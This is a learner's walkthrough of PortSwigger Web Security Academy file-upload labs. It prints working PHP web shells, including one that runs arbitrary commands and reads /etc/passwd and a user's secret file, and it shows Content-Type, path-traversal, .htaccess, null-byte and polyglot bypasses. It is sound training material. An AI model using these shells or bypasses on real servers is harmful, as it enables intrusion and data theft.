# File Upload Vulnerabilities — PortSwigger Web Security Academy

![file upload vulnerabilities](images/overview/file-upload.png)

﷽

## Concept

A file upload vulnerability occurs when an application lets users upload files without properly checking the file name, type, location, or contents. If an attacker can upload a script file into a folder that the server executes, that file runs on the server and gives the attacker remote code execution.

- **No validation:** a web shell (`.php`) uploaded as-is is stored in a web-accessible folder and executed when requested.
- **Content-Type checks:** the mime type comes from the request header, which the client controls, so it can be spoofed to look like an image.
- **Path traversal:** `../` in the uploaded file name changes where the file is saved.
- **Extension blacklists:** a custom `.htaccess` handler mapping, double extensions, or null-byte truncation of the file name can still land an executable file.
- **Content checks:** a polyglot file that is both a valid image and valid PHP passes content validation and still executes.
- **Prevention:** validate the extension, mime type, and file contents; store uploads outside the web root under random names; serve files as downloads and never execute user-uploaded files.

---

<details>
<summary>1. Remote code execution via web shell upload</summary>

**What I did:**

1. Login `wiener:peter`, open **My account**.
2. Create payload `exploit.php` (via nvim):

```
   <?php echo file_get_contents('/home/carlos/secret'); ?>
```

3. Upload via **Avatar** → select `exploit.php`.
4. In Burp → **Repeater** → `GET /files/avatars/exploit.php` → response contains the secret.
5. Copy the secret → **Submit solution** (Answer) → solved.

**Why it worked:** The upload function performs no validation, so a `.php` file is stored in a web-accessible folder and executed when requested.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | Upload `exploit.php` with `<?php echo file_get_contents('/home/carlos/secret'); ?>` | File stored |
| 2 | `GET /files/avatars/exploit.php` | Secret leaked |

**Screenshots:**

![In the screenshot: Login page — lab: RCE via web shell upload (not solved)](images/01-remote-code-execution-via-web-shell-upload/01-login.png)

![In the screenshot: My Account — logged in as wiener:peter](images/01-remote-code-execution-via-web-shell-upload/02-my-account.png)

![In the screenshot: Create payload exploit.php in nvim — file_get_contents('/home/carlos/secret')](images/01-remote-code-execution-via-web-shell-upload/03-payload-nvim.png)

![In the screenshot: File picker — select exploit.php to upload](images/01-remote-code-execution-via-web-shell-upload/04-file-picker.png)

![In the screenshot: Avatar upload success — no validation, file stored](images/01-remote-code-execution-via-web-shell-upload/05-avatar-uploaded.png)

![In the screenshot: Message — 'The file avatars/exploit.php has been uploaded'](images/01-remote-code-execution-via-web-shell-upload/06-uploaded-message.png)

![In the screenshot: Burp HTTP history — avatar upload request captured](images/01-remote-code-execution-via-web-shell-upload/07-burp-history.png)

![In the screenshot: Repeater — GET /files/avatars/exploit.php executes the shell](images/01-remote-code-execution-via-web-shell-upload/08-repeater-request.png)

![In the screenshot: My Account — view uploaded avatar](images/01-remote-code-execution-via-web-shell-upload/09-my-account-view.png)

![In the screenshot: Burp response — leaks /home/carlos/secret](images/01-remote-code-execution-via-web-shell-upload/10-burp-response.png)

![In the screenshot: Submit solution — paste the secret as Answer](images/01-remote-code-execution-via-web-shell-upload/11-submit-solution.png)

![In the screenshot: Lab solved — RCE via web shell upload](images/01-remote-code-execution-via-web-shell-upload/12-solved.png)

</details>

---

<details>
<summary>2. Web shell upload via Content-Type restriction bypass</summary>

**What I did:**

1. Login `wiener:peter`, open **My account**.
2. Create `exploit.php`: `<?php echo file_get_contents('/home/carlos/secret'); ?>`.
3. Upload via **Avatar** → rejected (`application/x-php not allowed`).
4. In Burp **Repeater**, change `Content-Type: application/x-php` → `image/jpeg`.
5. Resend → upload success → `GET /files/avatars/exploit.php` → secret.
6. Submit secret → solved.

**Why it worked:** The server checks only the request's Content-Type header, which the client controls — changing `application/x-php` to `image/jpeg` in Repeater bypasses it while the file stays PHP.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | Upload `exploit.php` with `Content-Type: application/x-php` | Rejected |
| 2 | Upload `exploit.php` with `Content-Type: image/jpeg` | Upload accepted |

**Screenshots:**

![In the screenshot: Login page — lab: Content-Type restriction bypass (not solved)](images/02-web-shell-upload-via-content-type-restriction-bypass/01-login.png)

![In the screenshot: My Account — logged in as wiener:peter](images/02-web-shell-upload-via-content-type-restriction-bypass/02-my-account.png)

![In the screenshot: File picker — select exploit.php](images/02-web-shell-upload-via-content-type-restriction-bypass/03-file-picker.png)

![In the screenshot: My Account — before upload](images/02-web-shell-upload-via-content-type-restriction-bypass/04-my-account.png)

![In the screenshot: Upload rejected — 'application/x-php not allowed' (only image/jpeg, image/png)](images/02-web-shell-upload-via-content-type-restriction-bypass/05-upload-rejected.png)

![In the screenshot: Burp HTTP history — upload request captured](images/02-web-shell-upload-via-content-type-restriction-bypass/06-burp-history.png)

![In the screenshot: Repeater — upload request with Content-Type: application/x-php](images/02-web-shell-upload-via-content-type-restriction-bypass/07-repeater.png)

![In the screenshot: Repeater — change Content-Type to image/jpeg (bypass the check)](images/02-web-shell-upload-via-content-type-restriction-bypass/08-repeater-2.png)

![In the screenshot: Repeater — GET /files/avatars/exploit.php returns the secret](images/02-web-shell-upload-via-content-type-restriction-bypass/09-get-file.png)

![In the screenshot: Submit solution — paste the secret as Answer](images/02-web-shell-upload-via-content-type-restriction-bypass/10-submit.png)

![In the screenshot: Lab solved — Content-Type restriction bypass](images/02-web-shell-upload-via-content-type-restriction-bypass/11-solved.png)

</details>

---

<details>
<summary>3. Web shell upload via path traversal</summary>

**What I did:**

1. Log in with `wiener:peter` and open **My account**.
2. Create the payload `collect-secret.php`:

```
   <?php echo file_get_contents('/home/carlos/secret'); ?>
```

3. Intercept the avatar upload (`POST /my-account/avatar`) and send it to **Repeater**.
4. Change the `filename` in the multipart body to use path traversal:

```
   filename="../collect-secret.php"
```

5. Send the request — the file is stored outside `avatars/` (response `200`).
6. Request `GET /files/collect-secret.php` — the PHP executes and returns the secret.
7. Submit the secret in the lab banner — **lab solved**.

**Why it worked:** The file name is used as the storage path without sanitisation; `../` moves the saved shell out of `avatars/` into the web root, where it executes.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `filename="../collect-secret.php"` | File stored outside avatars/ |
| 2 | `GET /files/collect-secret.php` | Secret returned |

**Screenshots:**

![In the screenshot: Login page — lab: path traversal (not solved)](images/03-web-shell-upload-via-path-traversal/01-login.png)

![In the screenshot: My Account — logged in as wiener:peter](images/03-web-shell-upload-via-path-traversal/02-my-account.png)

![In the screenshot: Payload folder — collect-secret.php ready](images/03-web-shell-upload-via-path-traversal/03-payload-folder.png)

![In the screenshot: First upload — file stored under avatars/ (not executed)](images/03-web-shell-upload-via-path-traversal/04-first-upload-avatar-dir.png)

![In the screenshot: Burp HTTP history — avatar upload request](images/03-web-shell-upload-via-path-traversal/05-http-history.png)

![In the screenshot: Repeater — POST /my-account/avatar](images/03-web-shell-upload-via-path-traversal/06-repeater-post-avatar.png)

![In the screenshot: Request body — filename field in multipart form](images/03-web-shell-upload-via-path-traversal/07-request-body-filename.png)

![In the screenshot: Lab still not solved — avatar not executable in avatars/](images/03-web-shell-upload-via-path-traversal/08-lab-not-solved.png)

![In the screenshot: Upload — avatars/collect-secret.php stored](images/03-web-shell-upload-via-path-traversal/09-uploaded-collect-secret.png)

![In the screenshot: Burp HTTP history (2) — second upload attempt](images/03-web-shell-upload-via-path-traversal/10-http-history-2.png)

![In the screenshot: Payload — collect-secret.php contents (file_get_contents)](images/03-web-shell-upload-via-path-traversal/11-payload-editor.png)

![In the screenshot: Request — filename='../collect-secret.php' (path traversal)](images/03-web-shell-upload-via-path-traversal/12-filename-traversal.png)

![In the screenshot: Response — Not Found (wrong traversal depth)](images/03-web-shell-upload-via-path-traversal/13-response-not-found.png)

![In the screenshot: Burp Decoder — inspect/encode the payload](images/03-web-shell-upload-via-path-traversal/14-decoder.png)

![In the screenshot: Repeater — traversal upload accepted (200)](images/03-web-shell-upload-via-path-traversal/15-repeater-traversal-upload.png)

![In the screenshot: Repeater — GET /files/collect-secret.php executes the shell](images/03-web-shell-upload-via-path-traversal/16-get-files-collect-secret.png)

![In the screenshot: My Account — view avatar after traversal](images/03-web-shell-upload-via-path-traversal/17-my-account-avatar.png)

![In the screenshot: 404 Not Found — wrong path attempt](images/03-web-shell-upload-via-path-traversal/18-404-not-found.png)

![In the screenshot: Secret — file_get_contents output (/home/carlos/secret)](images/03-web-shell-upload-via-path-traversal/19-secret-extracted.png)

![In the screenshot: My Account — refresh](images/03-web-shell-upload-via-path-traversal/20-my-account.png)

![In the screenshot: Lab solved — path traversal upload](images/03-web-shell-upload-via-path-traversal/21-lab-solved.png)

</details>

---

<details>
<summary>4. Web shell upload via extension blacklist bypass</summary>

**What I did:**

1. Log in with `wiener:peter` and open **My account**.
2. Try uploading `collect-secret.php` — the server rejects it (`Sorry, php files are not allowed`).
3. Upload a custom `.htaccess` that maps an arbitrary extension to PHP:

```
   addType application/x-httpd-php .133t
```

4. Upload the web shell with that extension, `collect-secret.133t`:

```
   <?php echo file_get_contents('/home/carlos/secret'); ?>
```

5. Request `GET /files/avatars/collect-secret.133t` — the `.htaccess` makes Apache run it as PHP.
6. The response returns the secret — submit it in the lab banner — **lab solved**.

**Why it worked:** Uploading `.htaccess` with `addType application/x-httpd-php .133t` teaches Apache to execute any `.133t` file as PHP, bypassing the extension blacklist.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | Upload `.htaccess` with `addType application/x-httpd-php .133t` | `.htaccess` stored |
| 2 | Upload `collect-secret.133t` with PHP content | File stored |
| 3 | `GET /files/avatars/collect-secret.133t` | Executed as PHP, secret returned |

**Screenshots:**

![In the screenshot: Login page — lab: extension blacklist bypass (not solved)](images/04-web-shell-upload-via-extension-blacklist-bypass/01-login.png)

![In the screenshot: My Account — logged in as wiener:peter](images/04-web-shell-upload-via-extension-blacklist-bypass/02-my-account.png)

![In the screenshot: Payload folder — collect-secret.php + .htaccess](images/04-web-shell-upload-via-extension-blacklist-bypass/03-payload-folder.png)

![In the screenshot: My Account — before upload](images/04-web-shell-upload-via-extension-blacklist-bypass/04-my-account-2.png)

![In the screenshot: Upload rejected — 'Sorry, php files are not allowed'](images/04-web-shell-upload-via-extension-blacklist-bypass/05-php-not-allowed.png)

![In the screenshot: Burp HTTP history — upload request](images/04-web-shell-upload-via-extension-blacklist-bypass/06-http-history.png)

![In the screenshot: Repeater — POST /my-account/avatar (php blocked)](images/04-web-shell-upload-via-extension-blacklist-bypass/07-repeater-post-php.png)

![In the screenshot: Upload .htaccess — 'addType application/x-httpd-php .133t' (200)](images/04-web-shell-upload-via-extension-blacklist-bypass/08-htaccess-upload.png)

![In the screenshot: Repeater — GET /files/avatars/.htaccess](images/04-web-shell-upload-via-extension-blacklist-bypass/09-get-htaccess.png)

![In the screenshot: 403 Forbidden — .htaccess not directly accessible](images/04-web-shell-upload-via-extension-blacklist-bypass/10-403-forbidden.png)

![In the screenshot: Upload shell as collect-secret.133t (maps to PHP via .htaccess)](images/04-web-shell-upload-via-extension-blacklist-bypass/11-upload-133t.png)

![In the screenshot: Repeater — GET /files/avatars/collect-secret.133t executes](images/04-web-shell-upload-via-extension-blacklist-bypass/12-get-133t.png)

![In the screenshot: Secret — file_get_contents output (/home/carlos/secret)](images/04-web-shell-upload-via-extension-blacklist-bypass/13-secret.png)

![In the screenshot: Submit solution — paste the secret as Answer](images/04-web-shell-upload-via-extension-blacklist-bypass/14-answer-submit.png)

![In the screenshot: Lab solved — extension blacklist bypass](images/04-web-shell-upload-via-extension-blacklist-bypass/15-lab-solved.png)

</details>

---

<details>
<summary>5. Web shell upload via obfuscated file extension</summary>

**What I did:**

1. Log in with `wiener:peter` and open **My account**.
2. Try uploading `collect-secret.php` — the server rejects it (`Sorry, only JPG & PNG files are allowed`).
3. Obfuscate the extension so the blacklist only sees the trailing `.jpg`: The upload succeeds, but Apache serves it as an image (not executed).

```
   filename="collect-secret.php.jpg"
```

4. Use a null byte to truncate the saved filename back to `.php`:

```
   filename="collect-secret.php%00.jpg"
```

5. Request `GET /files/avatars/collect-secret.php` — the file runs as PHP.
6. The response returns the secret — submit it in the lab banner — **lab solved**.

**Why it worked:** A double extension passes the JPG check, and the null byte (`%00`) truncates the saved file name to `.php`, so the stored file executes as PHP.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `filename="collect-secret.php.jpg"` | Upload accepted, served as image |
| 2 | `filename="collect-secret.php%00.jpg"` | Saved as `collect-secret.php`, executed as PHP |

**Screenshots:**

![In the screenshot: Login page — lab: obfuscated file extension (not solved)](images/05-web-shell-upload-via-obfuscated-file-extension/01-login.png)

![In the screenshot: My Account — logged in as wiener:peter](images/05-web-shell-upload-via-obfuscated-file-extension/02-my-account.png)

![In the screenshot: Payload folder — collect-secret.php](images/05-web-shell-upload-via-obfuscated-file-extension/03-payload-folder.png)

![In the screenshot: My Account — before upload](images/05-web-shell-upload-via-obfuscated-file-extension/04-my-account-2.png)

![In the screenshot: Upload rejected — 'Sorry, only JPG & PNG files are allowed'](images/05-web-shell-upload-via-obfuscated-file-extension/05-jpg-png-only.png)

![In the screenshot: Burp HTTP history — upload request](images/05-web-shell-upload-via-obfuscated-file-extension/06-http-history.png)

![In the screenshot: Repeater — POST /my-account/avatar (php blocked)](images/05-web-shell-upload-via-obfuscated-file-extension/07-repeater-post-php.png)

![In the screenshot: Upload obfuscated name — filename='collect-secret.php.jpg' (200)](images/05-web-shell-upload-via-obfuscated-file-extension/08-upload-php-jpg.png)

![In the screenshot: Repeater — GET /files/avatars/collect-secret.php.jpg (served as image)](images/05-web-shell-upload-via-obfuscated-file-extension/09-get-php-jpg.png)

![In the screenshot: Not executed — .jpg served as image, PHP not run](images/05-web-shell-upload-via-obfuscated-file-extension/10-not-executed.png)

![In the screenshot: Reference — ASCII table (for %00 null byte)](images/05-web-shell-upload-via-obfuscated-file-extension/11-ascii-table.png)

![In the screenshot: Upload with null byte — filename='collect-secret.php%00.jpg' (200)](images/05-web-shell-upload-via-obfuscated-file-extension/12-upload-nullbyte.png)

![In the screenshot: Repeater — GET /files/avatars/collect-secret.php (runs as PHP)](images/05-web-shell-upload-via-obfuscated-file-extension/13-get-php.png)

![In the screenshot: Secret — file_get_contents output (/home/carlos/secret)](images/05-web-shell-upload-via-obfuscated-file-extension/14-secret.png)

![In the screenshot: My Account — refresh](images/05-web-shell-upload-via-obfuscated-file-extension/15-my-account-3.png)

![In the screenshot: Lab solved — obfuscated file extension](images/05-web-shell-upload-via-obfuscated-file-extension/16-lab-solved.png)

</details>

---

<details>
<summary>6. Remote code execution via polyglot web shell upload</summary>

**What I did:**

1. Log in with `wiener:peter` and open **My account**.
2. Try uploading a normal `collect-secret.php.jpg` — rejected (`Error: file is not a valid image`).
3. Build a **polyglot** file `rce.php` that is a valid JPEG with PHP appended — no ExifTool needed, just glue a real JPEG and the code together: `shell.php` contains: The file keeps the JPEG header (passes the image check) and still ends with PHP.

```
   cat any-valid.jpg shell.php > rce.php
```

```
   <?php echo system($_GET['command']); ?>
```

4. Upload `rce.php` with `Content-Type: image/jpeg` — the content check sees a valid image and accepts it.
5. Request `GET /files/avatars/rce.php` — the PHP executes.
6. Run commands via the `command` parameter:

```
/files/avatars/rce.php?command=id
/files/avatars/rce.php?command=cat /etc/passwd
/files/avatars/rce.php?command=cat /home/carlos/secret
```

7. The response returns the secret — submit it in the lab banner — **lab solved**.

**Why it worked:** The polyglot file starts with valid JPEG data, so it passes the image/content check, but it also contains PHP code that executes when the file is requested as `.php`.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | Upload `rce.php` (polyglot JPEG+PHP) with `Content-Type: image/jpeg` | Upload accepted |
| 2 | `GET /files/avatars/rce.php?command=id` | Command output returned |
| 3 | `GET /files/avatars/rce.php?command=cat /home/carlos/secret` | Secret leaked |

**Screenshots:**

![In the screenshot: Login page — lab: polyglot web shell (not solved)](images/06-remote-code-execution-via-polyglot-web-shell-upload/01-login.png)

![In the screenshot: My Account — logged in as wiener:peter](images/06-remote-code-execution-via-polyglot-web-shell-upload/02-my-account.png)

![In the screenshot: Payload folder — collect-secret.php](images/06-remote-code-execution-via-polyglot-web-shell-upload/03-payload-folder.png)

![In the screenshot: Lab still not solved](images/06-remote-code-execution-via-polyglot-web-shell-upload/04-lab-not-solved.png)

![In the screenshot: Upload rejected — 'Error: file is not a valid image'](images/06-remote-code-execution-via-polyglot-web-shell-upload/05-upload-phpjpg-error.png)

![In the screenshot: Burp HTTP history — upload request](images/06-remote-code-execution-via-polyglot-web-shell-upload/06-http-history.png)

![In the screenshot: Repeater — POST /my-account/avatar (rce.php)](images/06-remote-code-execution-via-polyglot-web-shell-upload/07-repeater-post-rce.png)

![In the screenshot: Research — polyglot JPEG + PHP (valid image header + code)](images/06-remote-code-execution-via-polyglot-web-shell-upload/08-polyglot-research.png)

![In the screenshot: File manager — rce.jpg polyglot file](images/06-remote-code-execution-via-polyglot-web-shell-upload/09-file-manager-rce-jpg.png)

![In the screenshot: My Account — before upload](images/06-remote-code-execution-via-polyglot-web-shell-upload/10-my-account-2.png)

![In the screenshot: Upload rce.jpg — valid JPEG, passes content check](images/06-remote-code-execution-via-polyglot-web-shell-upload/11-upload-rce-jpg.png)

![In the screenshot: Repeater — POST rce.jpg (200)](images/06-remote-code-execution-via-polyglot-web-shell-upload/12-post-rce-jpg.png)

![In the screenshot: Upload rce.php as image/jpeg — polyglot accepted (200)](images/06-remote-code-execution-via-polyglot-web-shell-upload/13-upload-rce-php-polyglot.png)

![In the screenshot: Repeater — GET /files/avatars/rce.php executes the polyglot](images/06-remote-code-execution-via-polyglot-web-shell-upload/14-get-rce-php.png)

![In the screenshot: RCE — /files/avatars/rce.php?command=id](images/06-remote-code-execution-via-polyglot-web-shell-upload/15-command-id.png)

![In the screenshot: RCE — ?command=cat /etc/passwd](images/06-remote-code-execution-via-polyglot-web-shell-upload/16-command-passwd.png)

![In the screenshot: Repeater — GET rce.php (command execution)](images/06-remote-code-execution-via-polyglot-web-shell-upload/17-get-rce.png)

![In the screenshot: RCE — ?command=cat /home/carlos/secret leaks the secret](images/06-remote-code-execution-via-polyglot-web-shell-upload/18-command-secret.png)

![In the screenshot: RCE — ?command=cat /home/carlos/secret | uniq](images/06-remote-code-execution-via-polyglot-web-shell-upload/19-command-secret-uniq.png)

![In the screenshot: My Account — refresh](images/06-remote-code-execution-via-polyglot-web-shell-upload/20-my-account-3.png)

![In the screenshot: Lab solved — polyglot web shell RCE](images/06-remote-code-execution-via-polyglot-web-shell-upload/21-lab-solved.png)

</details>

---

<details>
<summary>7. Web shell upload via race condition</summary>

Status: Todo — not solved yet.

**Screenshots:** none yet.

</details>